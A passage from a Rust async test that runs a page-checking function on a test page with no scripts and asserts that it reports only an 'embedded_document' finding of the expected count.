                    let page = Page {
                        url: https(&format!("https://page.test/{path}"))?,
                        scripts: BTreeMap::new(),
                        inline: BTreeMap::new(),
                        inline_nonce: None,
                    };
                    let report = check_page(
                        &fixture.client,
                        page,
                        Instant::now() + Duration::from_secs(5),
                    )
                    .await;
                    assert!(report.coverage_errors.is_empty());
                    assert_eq!(
                        report
                            .findings
                            .iter()
                            .map(|finding| (finding.code.as_str(), finding.count))
                            .collect::<Vec<_>>(),
                        [("embedded_document", count)]
                    );
                }
                Ok(())
            })
            .await
    }
}
